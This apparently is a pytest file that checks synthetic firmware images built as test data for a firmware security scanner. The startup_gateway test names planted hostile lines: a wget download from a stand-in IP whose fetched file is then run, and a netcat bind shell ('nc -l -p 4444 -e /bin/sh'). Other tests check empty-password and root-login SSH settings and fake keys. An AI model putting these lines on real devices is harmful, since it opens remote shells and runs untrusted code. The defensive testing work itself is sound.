"""Checks the fake firmware itself (Member B). If these pass, the data matches what the engine tests expect."""
import json

import pytest

from backend import inventory
from testdata import build_testdata as td

THRESHOLD = 7.2          # default entropy_threshold
PACKED = {
    "packed_sensor": {"lib/modules/blob.bin", "usr/bin/sensord"},
    "false_positives": {"usr/share/help.zip", "usr/share/logo.png"},   # compressed formats, not packed
}
EXPECTED_FILES = {"clean_router": 9, "secrets_camera": 12, "startup_gateway": 11,
                  "packed_sensor": 11, "false_positives": 13}


@pytest.fixture(scope="module")
def built():
    return td.build_all()


def test_five_folders_with_the_expected_file_counts(built):
    assert {name: len(files) for name, files in built.items()} == EXPECTED_FILES


def test_building_twice_gives_identical_files_and_zips(built):
    again = td.build_all()
    assert again == built
    for name in built:
        assert td.make_zip(built[name]) == td.make_zip(again[name])


def test_files_on_disk_match_the_built_data(tmp_path):
    built = td.write_all(tmp_path / "firmware", tmp_path / "zips")
    for name, files in built.items():
        for path, data in files.items():
            assert (tmp_path / "firmware" / name / path).read_bytes() == data
        assert (tmp_path / "zips" / f"{name}.zip").read_bytes() == td.make_zip(files)


@pytest.mark.parametrize("name", EXPECTED_FILES)
def test_manifest_declares_every_file_but_itself(built, name):
    files = built[name]
    manifest = json.loads(files["manifest.json"])
    assert set(manifest["files"]) == set(files) - {"manifest.json"}
    assert manifest["name"] and manifest["vendor"] and manifest["version"]


@pytest.mark.parametrize("name", EXPECTED_FILES)
def test_manifest_hashes_are_right_except_the_planted_one(built, name):
    files = built[name]
    declared = json.loads(files["manifest.json"])["files"]
    wrong = {path for path, digest in declared.items() if digest != td.sha256(files[path])}
    assert wrong == ({"etc/init.d/rcS"} if name == "startup_gateway" else set())


@pytest.mark.parametrize("name", EXPECTED_FILES)
def test_only_the_intended_files_have_high_entropy(built, name):
    high = {path for path, data in built[name].items() if inventory.entropy(data) >= THRESHOLD}
    assert high == PACKED.get(name, set())


@pytest.mark.parametrize("name", EXPECTED_FILES)
def test_file_types_are_what_the_rules_expect(built, name):
    kinds = {path: inventory.file_type(data[:4096]) for path, data in built[name].items()}
    assert kinds["bin/busybox"] == kinds["sbin/httpd"] == "elf"
    assert kinds["etc/init.d/rcS"] == "script"
    if name == "packed_sensor":
        assert kinds["usr/bin/sensord"] == "elf" and kinds["lib/modules/blob.bin"] == "binary"
    if name == "false_positives":
        assert kinds["usr/share/help.zip"] == "zip" and kinds["usr/share/logo.png"] == "png"


def test_clean_router_has_nothing_a_rule_should_flag(built):
    text = b"\n".join(built["clean_router"].values()).lower()
    for bad in (b"http://", b"telnet", b"permitrootlogin yes", b"private key", b"akia", b"password="):
        assert bad not in text


def test_secrets_camera_has_each_planted_item_on_the_expected_line(built):
    files = built["secrets_camera"]
    conf = files["etc/camera.conf"].decode().splitlines()
    assert conf[2].startswith("admin_password=") and len(conf[2].split("=")[1]) == 16
    assert conf[3].startswith("api_key=") and len(conf[3].split("=")[1]) == 24
    shadow = files["etc/shadow"].decode().splitlines()
    assert shadow[0].startswith("root::") and shadow[1].startswith("support:$1$")
    assert files["etc/ssh/sshd_config"].decode().splitlines()[:2] == ["PermitRootLogin yes", "PermitEmptyPasswords yes"]
    assert files["etc/ssl/device.key"].decode().splitlines()[0] == "-----BEGIN RSA PRIVATE KEY-----"
    assert b"AKIAFAKETESTKEY01234" in files["usr/bin/uploader"]


def test_startup_gateway_has_each_planted_line_where_expected(built):
    files = built["startup_gateway"]
    rcs = files["etc/init.d/rcS"].decode().splitlines()
    assert rcs[3].startswith("telnetd") and rcs[4].startswith("wget http://203.0.113.50/") and rcs[5] == "/tmp/agent &"
    assert files["etc/init.d/S99monitor"].decode().splitlines()[1] == "nc -l -p 4444 -e /bin/sh &"
    assert files["etc/inetd.conf"].decode().startswith("telnet ")


def test_false_positives_has_the_look_alikes_on_the_expected_lines(built):
    files = built["false_positives"]
    conf = files["etc/app.conf"].decode().splitlines()
    assert conf[0].startswith("#") and "CHANGE_ME" in conf[1] and "<your-token-here>" in conf[2]
    assert "YOUR_API_KEY" in conf[3] and "192.168.1.1" in conf[4] and "255.255.255.0" in conf[5]
    assert conf[6] == "app_version=1.2.3.4"
    assert files["etc/init.d/rcS"].decode().splitlines()[2].startswith("# telnetd")
    readme = files["usr/share/README"].decode().splitlines()
    assert "www.example.com" in readme[0] and "AKIAIOSFODNN7EXAMPLE" in readme[1]


@pytest.mark.parametrize("name", EXPECTED_FILES)
def test_backend_accepts_each_zip_and_inventories_every_file(analyst, built, name):
    reply = analyst.upload(td.make_zip(built[name]), name=f"{name}.zip")
    assert reply.status_code == 200, reply.text
    scan = analyst.get(f"/api/scans/{reply.json()['scan']['id']}").json()["scan"]
    result = scan["result"]
    assert scan["status"] == "completed"
    assert {i["path"] for i in result["inventory"]} == set(built[name])
    assert result["manifest"]["declared"] is True
    assert result["manifest"]["declared_files"] == len(built[name]) - 1
    high = {i["path"] for i in result["inventory"] if i["entropy"] >= THRESHOLD}
    assert high == PACKED.get(name, set())